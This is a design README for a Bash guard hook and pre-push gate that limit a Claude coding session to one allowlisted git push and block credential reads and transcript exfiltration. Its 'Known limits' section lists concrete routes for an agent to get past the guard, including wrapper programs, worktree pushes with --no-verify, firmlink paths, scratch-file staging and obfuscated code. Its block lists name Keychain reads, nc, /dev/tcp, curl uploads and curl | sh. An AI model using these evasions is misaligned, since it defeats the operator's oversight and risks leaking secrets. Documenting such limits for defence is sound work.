# claude-infra's one allowed remote

This repository may leave a workstation by **one** path: `git push [-u] origin <branch>` to the
GitHub repository named in `bin/claude_infra_remote.conf`, with the visibility that file pins
(`EXPECTED_VISIBILITY`), for a branch under an allowed prefix (`chore/`, `docs/`, `feature/`,
`fix/`), never `main`, which lands only by pull request. This document describes how that path is
guarded, and what the operator does once to open it.

The rulings quoted below were made 2026-11-03 for the private predecessor of this repository; the
visibility requirement became a pinned setting on 2026-12-20, so the same gate guards a public
repository.

## What the guard and gate are: accident prevention

Operator ruling, 2026-11-04 (verbatim): "The "real boundary" question:  I accept the gaurd plus
pre-push gate as sufficient accident prevention."

The Bash guard and the pre-push gate are **accident prevention, not a security boundary**. They
stop the ordinary ways a Claude session could, by mistake, push claude-infra somewhere other than
the allowlisted repository, read a credential, or ship a Claude transcript off the machine. They
do not stop code that is written to get around them. Those routes are listed under
[Known limits](#known-limits-deliberate-evasion-accepted-2026-11-04), and the operator accepted
them on 2026-11-04.

## Rulings (operator, 2026-11-03, verbatim)

- Mandate: "Secrets such as Claude account information and account-related keys must never leave
  this MacBook."
- "Prepare claude-infra for fitness as a private remote:
  1. Remove the 38 Claude-Session trailers, which needs another filter-repo.
  2. Close the guard's gaps:
     - it doesn't stop Keychain access (security find-generic-password), gh auth token, or reads
       of history.jsonl and projects/;
     - it can be bypassed by pushing from a sibling worktree, by gh repo create --source, or by
       send-pack.
  3. Fix sync-sandbox.sh, the cause of exposure 2.
  4. Add an ignore rule for skills/.trash/.
  5. Add a pre-push gate that refuses unless the target is the one allowlisted private repo and
     gitleaks passes."
- "Also change as recommended:
  - Narrow the ban to a single allowlisted URL.
  - You add the remote yourself with !; Claude may only run git push origin main, after checking
    the configured URLs.
  - All gh repo create/edit and remote changes stay blocked."

## The allowlist: one file

`bin/claude_infra_remote.conf` holds `ALLOWED_REMOTE_NAME=origin`,
`ALLOWED_REMOTE_URL=<the repository's ssh URL>`, `DEFAULT_BRANCH=main` (never
pushed: protected, lands by pull request), `ALLOWED_BRANCH_PREFIXES=chore/ docs/ feature/ fix/`
and `GITHUB_REPO=<owner>/<repo>`. The Bash guard, the pre-push gate, the hook installer and
`backup-claude-infra.sh` all read it. Changing it changes what may leave the machine, so changing it
is an operator decision.

## Layers

| Layer | File | What it stops |
|---|---|---|
| Bash guard, rule 1 (PreToolUse, every Claude session) | `bin/guard_bash_exfil.py` | Every push except `git push [-u] origin <branch>`, where `<branch>` is `<allowed prefix><name>` in plain path segments (no refspec, `..`, `.lock` or `@{`) and never `main`, which must be alone in the Bash command (optionally after `cd`, or with `2>&1`), from the **primary** checkout, with both `git remote get-url --push --all origin` and `git ls-remote --get-url origin` equal to the allowlisted URL. Also: no extra `remote.origin.*` keys, no `core.sshCommand`, no transport-affecting `GIT_*` variables, and the **pinned install**: the manifest `.git/hooks/claude-infra-gate.sha256` matches the installed gate, commit-msg hook, gitleaks toml, waiver file and conf (and the global dispatcher, when `core.hooksPath` points at it), `pre-push` is executable, and the installed conf agrees with `bin/claude_infra_remote.conf`. Wherever claude-infra could be the repository (any candidate cwd, `-C`, `--git-dir`, `GIT_DIR`, a sibling worktree, a clone, shallow clone or content copy): blocks `send-pack`, `http-push`, `fast-export`, `daemon`, `send-email`, `bundle create`, `subtree push`, every `git remote` write, `-c`/`--config-env`/`GIT_CONFIG_*`, non-trivial `GIT_*` variables, `git config` writes outside a safe list, command-running options (`rebase -x`, `bisect run`, `submodule foreach`, `filter-branch`, `--upload-pack`, …) and unknown subcommands. In the primary checkout it blocks git operations that would change the guard's own files (`merge`, `reset`, `checkout`/`restore` from a rev, `cherry-pick`, `stash pop`) and `pull`/`am`/`apply`. Blocks running the installer, cloning or recursively copying claude-infra, and sending it over the network (`scp`, `rsync host:`, `curl` uploads, a producer piped to `ssh`/`nc`, `/dev/tcp`). Blocks Bash writes to claude-infra's `.git/`, the primary's `hooks/`, the guard, conf, installer and `.gitleaksignore`, `~/.gitconfig`, `~/.config/git/`, `~/.ssh/config` and `~/.claude/settings.json`. From **any cwd**: every `gh repo create/edit/rename/delete/fork/sync/archive/transfer` (flags anywhere), `gh gist`, `gh alias set/import/delete`, non-built-in gh commands (aliases, extensions), `gh config set`, `gh api` with a write method, and GraphQL that is not visibly a read query. |
| Bash guard, rule 2 (two tiers since 2026-11-04) | same | **Strict tier, any access refused:** Keychain reads (`security find-*`/`dump-keychain`/`export`), `gh auth token`, `gh auth status -t`/`--show-token[=…]`, `git credential fill` and credential helpers, also behind redirections, wrappers, `xargs` or a variable program; any reference to `~/.claude/.credentials*`, `~/.claude.json*`, `remote-settings.json*`, `shell-snapshots/`, `session-env/`, `backups/`, `todos/`, `statsig/`, `telemetry/` or `debug/`; recursive readers and archivers pointed at `~/.claude` or above it; Python (direct, or through `conda`/`uv`/`pixi`/`poetry`/… `run`) whose visible text opens a credential store, `~/.claude.json`, `remote-settings` or a Keychain/`.p12` file. **Transfer tier, local reads allowed:** `history.jsonl`, `projects/` (except `projects/<slug>/memory/`), `sessions/`, `file-history/`, `paste-cache/`, `handoffs/`. Refused only when copied or moved out of `~/.claude` (`cp`, `mv`, `ditto`, `install`, `dd`, `rsync`, `scp`, `rclone`), archived (`tar`, `zip`, `7z`, `pax`, `cpio`, `hdiutil`, …), named by a network tool or gh write (`curl -T/-F/--data @…`, `wget --post-file`, `gh gist`, `gh api --input`, …), fed through `xargs`/`find -exec` to one of those, read by Python that also uses a network or copy primitive, or read anywhere in a command that also reaches the network (a pipe into `curl`/`ssh`/`nc`, `/dev/tcp`, `git push`). A copy into `~/.claude/handoffs/` (the `/handoff` emergency tranche) stays allowed. Matching follows brace expansion, globs in any path component, variables (unknown ones count as "anything"; a variable assigned from a transcript path carries the tier), symlink aliases, every candidate `cd`, `$HOME` and `tar -C`. |
| Bash guard, `git config --file` (2026-11-04) | same | A relative `--file`/`-f`/`-f<path>`/`--file=` is resolved against the `-C` chain, the cwd and the git dir, so a write that lands in claude-infra's `.git/config` (remote, `url.*`, `core.hooksPath`, `include.path`, `core.fsmonitor`, `credential.*`) is refused however it is spelled. |
| Bash guard, malformed input (2026-11-04) | same | Non-JSON input, a payload that is not an object, a non-object `tool_input`, a non-string command or cwd, and any internal error exit 2 with a one-line reason (fail closed). An empty command is allowed. |
| Pre-push gate (fail-closed **when it runs**: primary checkout, no `--no-verify`) | `hooks/claude-infra-pre-push` → `.git/hooks/pre-push` | Refuses unless: every pinned file matches the manifest; the remote and URL are the allowlisted ones; exactly one ref is pushed, `refs/heads/<branch>`→the same name, `<branch>` under an allowed prefix and never `main` (`REFUSE=default_branch`), not a delete, and a fast-forward when the branch already exists on GitHub (a new branch is scanned over all its history); `gh api repos/rad-jjleelab/claude-infra` reports the visibility pinned as `EXPECTED_VISIBILITY` in the conf (absent = private), `full_name` exactly `GITHUB_REPO` and `fork` false (draft 2026-12-20, so claude-infra can be published without bypassing the gate); gitleaks is installed and passes over the pushed range (all history on the first push) and the pushed tree (archives unpacked), with the **installed** toml, `--ignore-gitleaks-allow` and no `.gitleaksignore`; and the mandate scan is clean. The scan reads added lines with `--text` (binary content too), every path (case-insensitively), commit messages and identities (names and emails). Fix round 2: the gate runs as `/usr/bin/python3 -I` (its shebang) with `/usr/bin/git`, and runs only the gh, gitleaks and ssh binaries the installer **pinned** by absolute path and sha256; it refuses when `GIT_SSH`/`GIT_SSH_COMMAND`/`core.sshCommand` is set, when the `ssh` on PATH is not the pinned one, or when `ssh -G github.com` reports a HostName other than `github.com`/`ssh.github.com` or any ProxyCommand/ProxyJump (a `~/.ssh/config` reroute passes every URL check). It refuses non-noreply emails, Claude-Session trailers, claude.ai session/share/chat URLs, `sk-ant-` keys, private keys, Claude account fields, subject labels, denylisted paths and binary files. Draft 2026-12-20: also PHI shapes with values (DICOM PHI attributes, labelled DOB/MRN, SSN-shaped numbers, DICOM caret names, BIDS sessions named by date), identifiers split across string literals, data-like files (tables, imaging, arrays, archives, documents), REDCap/DICOM/sourcedata/PHI paths, the pushed branch name, a `filter=` (git-lfs) in `.gitattributes`, and binaries relabelled by `.gitattributes` (detected from the bytes). Findings are redacted. |
| Fix round 2 additions (guard) | same | Paths are expanded the way the shell does it: `~user`, `~+`, `~-`, braces, globs and zsh qualifiers (`dir(/)`) in `-C`, `--git-dir`, `cd` and write targets; a glob that matches nothing or several directories is **unresolved**, which fails closed wherever claude-infra is reachable. Every comparison is **case-folded** (APFS: `~/.CLAUDE`, `~/.GITCONFIG`, `GIT push`, `COMMAND git`). `xargs -I`/`find -exec` `{}` is an unknown value. `GIT_COMMON_DIR`/`GIT_OBJECT_DIRECTORY`/`GIT_ALTERNATE_OBJECT_DIRECTORIES`/`GIT_INDEX_FILE` into claude-infra, any `objects/info/alternates` write, and a push of a claude-infra commit from another repository are blocked. Bash writes into every `PATH` directory, every directory holding git/gh/gitleaks/python3/ssh/security/bash/zsh/sh, `~/.local/bin`, `/opt/homebrew/{bin,sbin}`, `/usr/local/{bin,sbin}`, all of `~/.ssh`, `~/.config/ralph/` and the shell rc files are blocked. Uploads (`curl`/`wget`/`gh issue|pr|release|api|…`) are judged on every argument value and on `$(…)` that reads claude-infra. A shell or `eval` fed text the guard cannot read is blocked from **any** cwd. The guard's own git queries run `/usr/bin/git`. |
| Commit-msg hook | `hooks/claude-infra-commit-msg` → `.git/hooks/commit-msg` | New Claude-Session trailers and claude.ai session URLs. |
| Reviewed waivers | `.git/hooks/claude-infra-gate.allow` (the **installed** copy of `hooks/claude-infra-gate.allow`) | Nothing, until the operator uncomments a line and re-installs. A waiver in the pushed commit or the working tree is ignored. |
| Installer (operator-only) | `bin/install_claude_infra_hooks.sh` | Copies the gate and its policy into `.git/hooks/` and writes the manifest. The guard refuses to let Claude run it (except `--check`). |
| Edit/Write deny rules (proposed, below) | `~/.claude/settings.json` | Edits to `.git/**`, the allowlist, the guard, the gate, the installer, `settings.json`, `~/.ssh/config` and the global git config through Claude's file tools. The Bash guard cannot see those edits. |

### What each layer does not cover

- The pre-push gate runs only when git runs the hook: a push from the **primary** checkout
  without `--no-verify`. A push with `--no-verify`, a push from a linked worktree (see "Hook
  dispatch and worktrees") and a push by any script the guard does not read all skip it.
- GitHub's settings constrain only the allowlisted repository. They do nothing about a push to
  any other URL.
- **No layer stops arbitrary code that is written to push claude-infra, or copy a transcript, to
  somewhere else.** That is the deliberate-evasion case the operator accepted on 2026-11-04.

### Known limits (deliberate evasion, accepted 2026-11-04)

The prior adversarial review (2026-11-04) reported five routes that defeat the guard when code is
written to get around it. The operator ruled the guard plus the gate sufficient as accident
prevention, so these stay open and are recorded here:

1. **Wrapper programs the guard does not model.** `xcrun`, `taskpolicy`, `conda run`,
   `uv`/`poetry`/`pixi run`, `npx`/`uvx`, `direnv exec`, `screen -dm`, `tmux new`, `lldb --`,
   `at` and zsh's `-` precommand run `git`, `gh` or `security` without the guard seeing them.
   (Since 2026-11-04 the guard does read Python run through `conda`/`uv`/`pixi`/`poetry`/…
   `run` for credential-store opens; it does not model those wrappers for git, gh or security.)
2. **A repository created in the same command.** `git -C <claude-infra> worktree add /tmp/w &&
   git -C /tmp/w push --no-verify …`, or `git init`/`clone` plus a fetch of claude-infra and a
   push, in one command. The guard checks repository identity before the command runs, when
   that repository does not exist yet; a linked worktree also skips the gate.
3. **APFS firmlink paths.** `/System/Volumes/Data/Users/<user>/…` is the same file as
   `~/…` but is not normalised, so path-based rules (writes to protected files, rule 2
   paths, recursive copies of `~/.claude`) pass when spelled that way. Git commands that the
   guard classifies through `git rev-parse` are still judged correctly.
4. **zsh/POSIX commands built at run time.** `chdir`, the `cdpath` array, `cd -P` with
   `chase_dots`, `set -- …; "$@"`, `${=var}`, `function f { … }`, `trap` bodies, `repeat` and
   `${(e)…}` are not modelled.
5. **Globbed program names and zsh `**` in rule 2.** `/usr/bin/sec* find-generic-password`, a
   recursive `**` glob, and a credential command or path inside another program's script text
   (`awk 'BEGIN{system(…)}'`, `sqlite3 … ".shell …"`, `vim -c '!…'`, `make -f /dev/stdin`).

Other residual limits, also by design:

- **Two-step staging through a scratch file passes**: `git archive -o /tmp/x.tar HEAD`, or
  `jq … t.jsonl > /tmp/x`, in one command and `scp /tmp/x host:` in a later one. The guard judges
  what a command names, and `/tmp/x` is neither claude-infra nor a transcript store. (Both steps
  in ONE command are refused.) Copying a transcript through a redirection or the clipboard
  (`cat t.jsonl > /tmp/x`, `| pbcopy`) is a local read as far as the guard can tell.
- A script already on disk (`bash x.sh`, `python3 x.py`) is not read. Only a file written earlier
  in the same Bash command is parsed. Aliases and functions in the operator's own shell snapshot
  are invisible to it.
- Interpreter code is checked by text. String concatenation (`'gi'+'t'`) is joined, gh writes and
  git push/remote are matched, and literal paths into claude-infra count; code assembled at run
  time any other way (`chr()`, base64 decoded inside Python) passes.
- A variable filled by `read` (`… | while read f; do cp "$f" /tmp; done`) is an unknown value,
  not a transcript path.
- Package managers (`pip install`, `brew install`, `conda install`) write into PATH directories
  without the guard seeing a write. The pinned gate does not run PATH binaries, so this cannot
  neuter the gate, but a shim could still run when Claude later invokes that program.

## Operator one-time steps (in this order)

0. **Run the guard with the system interpreter.** In `~/.claude/settings.json`, set the
   PreToolUse Bash hook command to `/usr/bin/python3 -I -S ~/.claude/bin/guard_bash_exfil.py`, so
   a `python3` shim earlier on PATH (a conda env's `bin/`, `~/.local/bin`) cannot replace the
   guard. The guard is stdlib-only. Also consider the deny rules below.
1. **Repository settings** (the owner's, on GitHub): branch protection on `main` with a required
   CODEOWNERS review, force pushes and deletions disabled; Actions disabled or restricted to
   approved runs; secret scanning and push protection on. The visibility must equal the conf's
   `EXPECTED_VISIBILITY`.
2. **Point `origin` at the allowlisted URL** (`ALLOWED_REMOTE_URL` in
   `bin/claude_infra_remote.conf`):
   `! git -C <clone> remote set-url origin <ALLOWED_REMOTE_URL>`
3. **Install the hooks:** `! bash <clone>/bin/install_claude_infra_hooks.sh`. It copies the gate,
   the commit-msg hook, the gitleaks toml, the waiver file and the allowlist conf into
   `.git/hooks/`, and pins all of them, plus the global dispatcher if `core.hooksPath` uses one,
   in `.git/hooks/claude-infra-gate.sha256`. Re-run it after reviewing any change to
   `hooks/claude-infra-*`, `bin/claude_infra_remote.conf` or the global dispatcher; until you
   do, tracked edits change nothing that runs. `--check` reports drift without installing. It
   also pins `gh`, `gitleaks` and `ssh` as found on your PATH
   (`<sha256>  tool:<name>=<realpath>`); after `brew upgrade gh gitleaks` the gate refuses
   (`REFUSE=tool_pin_mismatch`) until you review and re-run it. The gate also needs
   `ssh -G github.com` to report `hostname github.com` with no ProxyCommand/ProxyJump.
4. **Pre-flight:** `! cd <clone> && .git/hooks/pre-push --dry-run`. This uses the installed
   policy (running `hooks/claude-infra-pre-push --dry-run` instead uses the tracked files beside
   it), and must print `dry run: clean`.
5. Then branches may be pushed with `git push [-u] origin <prefix>/<name>`; `main` lands only by
   pull request.

## History

This repository was published from a private predecessor with a single, re-scanned root
commit; the predecessor's history is not part of it. Two rules come from that history: the
first push there was refused on ssh targets written as `<user>@<login host>` (hostnames, not
mailboxes), which became the conf's `SSH_LOGIN_HOST_REGEX` (operator decision 2026-11-04,
empty in a public repository), and on subject-label-shaped test fixtures, which became
synthetic values built at run time. Institutional mailboxes remain personal identifiers that
must not be pushed.

## Landing changes to the guard's own files

The guard blocks Claude, in the primary checkout, from any git operation that would change
`hooks/`, `bin/guard_bash_exfil.py`, `bin/claude_infra_remote.conf`,
`bin/install_claude_infra_hooks.sh` or `.gitleaksignore` (a merge, reset, checkout or restore from
a rev, cherry-pick or stash pop), and from `pull`, `am` and `apply` there. Work on these files
happens in `/worktree-push` seats as usual. Landing it is the operator's step:
`! git -C <clone> merge --ff-only <branch>`, then step 3 if
`hooks/` or the conf changed.

## Hook dispatch and worktrees

The global `core.hooksPath` (`~/.config/git/hooks/_dispatch`) chains to
`$(git rev-parse --git-dir)/hooks/<name>`. From the primary checkout that is `.git/hooks`, so the
gate runs. From a linked worktree it is `.git/worktrees/<n>/hooks`, which is empty, so pushes and
commits made there skip both hooks. That is why the guard allows Claude's push only from the
primary checkout. Operator pushes should also come from the primary. A one-line fix in the
dispatcher would close the gap for everyone: use `git rev-parse --git-common-dir` there. That file
is outside this repository.

## Proposed Edit/Write deny rules (not applied)

Add these to `permissions.deny` in `~/.claude/settings.json` (paths starting `//` are absolute).
Claude Code checks the resolved real path, so `~/.claude/bin/...` is covered by the
`claude-infra/bin` entries.

```json
{
  "permissions": {
    "deny": [
      "Edit(<clone>/.git/**)",
      "Write(<clone>/.git/**)",
      "Edit(<clone>/bin/claude_infra_remote.conf)",
      "Write(<clone>/bin/claude_infra_remote.conf)",
      "Edit(<clone>/bin/guard_bash_exfil.py)",
      "Write(<clone>/bin/guard_bash_exfil.py)",
      "Edit(<clone>/bin/install_claude_infra_hooks.sh)",
      "Write(<clone>/bin/install_claude_infra_hooks.sh)",
      "Edit(<clone>/hooks/**)",
      "Write(<clone>/hooks/**)",
      "Edit(<clone>/.gitleaksignore)",
      "Write(<clone>/.gitleaksignore)",
      "Edit(~/.ssh/config)",
      "Write(~/.ssh/config)",
      "Edit(~/.claude/settings.json)",
      "Write(~/.claude/settings.json)",
      "Edit(~/.gitconfig)",
      "Write(~/.gitconfig)",
      "Edit(~/.config/git/**)",
      "Write(~/.config/git/**)",
      "Edit(~/.ssh/**)",
      "Write(~/.ssh/**)",
      "Edit(~/.config/ralph/**)",
      "Write(~/.config/ralph/**)",
      "Edit(~/.zshrc)", "Write(~/.zshrc)", "Edit(~/.zshenv)", "Write(~/.zshenv)",
      "Edit(~/.zprofile)", "Write(~/.zprofile)", "Edit(~/.zlogin)", "Write(~/.zlogin)",
      "Edit(~/.bashrc)", "Write(~/.bashrc)", "Edit(~/.bash_profile)", "Write(~/.bash_profile)",
      "Edit(~/.profile)", "Write(~/.profile)",
      "Edit(~/.git-credentials)", "Write(~/.git-credentials)",
      "Edit(~/.local/bin/**)", "Write(~/.local/bin/**)",
      "Edit(~/Local/bin/**)", "Write(~/Local/bin/**)",
      "Edit(//opt/homebrew/bin/**)", "Write(//opt/homebrew/bin/**)",
      "Edit(//opt/homebrew/sbin/**)", "Write(//opt/homebrew/sbin/**)",
      "Edit(//opt/homebrew/Cellar/**)", "Write(//opt/homebrew/Cellar/**)",
      "Edit(//usr/local/bin/**)", "Write(//usr/local/bin/**)",
      "Edit(~/miniforge3/envs/*/bin/**)", "Write(~/miniforge3/envs/*/bin/**)",
      "Edit(~/miniforge3/bin/**)", "Write(~/miniforge3/bin/**)"
    ]
  },
  "hooks": {
    "PreToolUse": [
      {"matcher": "Bash", "hooks": [{"type": "command",
        "command": "/usr/bin/python3 -I -S ~/.claude/bin/guard_bash_exfil.py"}]}
    ]
  }
}
```

The `hooks` entry shows only the changed command; keep the other hooks you have. The PATH entries
mirror what the Bash guard protects (fix round 2, D6); extend them if your PATH gains a
user-writable directory before `/usr/bin`.

Permission rules match whole files, so the `settings.json` entries also stop Claude from editing
any other part of that file (for example, `/update-config`). If only the `hooks` block should be
frozen, the alternative is a PreToolUse `Edit|Write` hook script. It would refuse a
`settings.json` edit whose result changes `hooks`. The claude-infra entries name the primary
checkout only, so edits in `/worktree-push` seats are unaffected. They reach the primary by the
operator's merge (see "Landing changes to the guard's own files").

## Side effects to know about

- In claude-infra itself, Claude cannot use `git -c`, `GIT_*` variables other than identity and
  pathspec ones, `git config` keys outside the safe list, `rebase -x` and similar options, or
  unknown git subcommands. It also cannot clone or `cp -R` the repository.
- gh commands that are not gh built-ins (your aliases, extensions) are blocked in every
  repository, because the guard cannot see what they expand to.
- `gh api` writes are blocked for Claude in **every** repository. That includes posting `hpc-ci`
  statuses or PR comments by hand. Scripts such as `hpc/ci_pr.sh` are unaffected, because the
  guard sees only `bash hpc/ci_pr.sh`.
- Since 2026-11-04, local reads of `projects/`, `history.jsonl`, `sessions/` and `handoffs/` are
  allowed again, so the transcript steps of `/handoff` (context proxy and emergency tranche, whose
  `cp` lands inside `~/.claude/handoffs/`), `/recover`, `/handoff-from-transcript`,
  `docs/transcript-extraction.md` and workflow-journal diagnosis work. Copying one of them out of
  `~/.claude`, archiving it, or reading it in a command that also reaches the network is still
  refused; the operator runs that with `!` if it is ever needed.
- Fix round 2: Bash cannot write into PATH directories, tool directories, `~/.ssh/` or the
  shell rc files (operator `!` only); `curl … | sh`, `base64 -d | sh`, `bash -c "$X"` and
  `eval "$X"` are blocked from every cwd (`eval "$(conda shell.zsh hook)"`, brew/pyenv/direnv
  and similar setup tools are exempt); `grep -r … /` and `tar`/`rsync` at `/` count as reading
  `~/.claude`; `find /` (names only) does not.
- `skills/marker/config/llm_services.env` stays in the repo tree, because six marker scripts read
  it. It is ignored, denylisted by the gate (`*.env`), and excluded by `sync-sandbox.sh`. Keep it
  mode 600.

## Tests

- `python3 -m pytest tests/test_guard_bash_exfil.py` (guard)
- `python3 -m pytest tests/test_guard_regression_workflows.py` (the operator's real workflows —
  memory notes, `/handoff`, `/recover`, `/handoff-from-transcript`, workflow diagnosis, the HPC
  scripts, `worktree-*` — plus the accidents that must stay blocked, run as the hook runs them:
  `/usr/bin/python3 -I -S`, real `HOME`; operator ruling 2026-11-04, item 5. A verifier checks
  against this suite, with no open-ended bypass hunting.)
- `bash tests/test_claude_infra_gate.sh` (gate, commit-msg hook, installer, end-to-end refusal)
- `bash tests/test_sync_sandbox.sh` (sandbox stager)
- `bash tests/test_backup_remote_invariant.sh` (backup Phase 1)
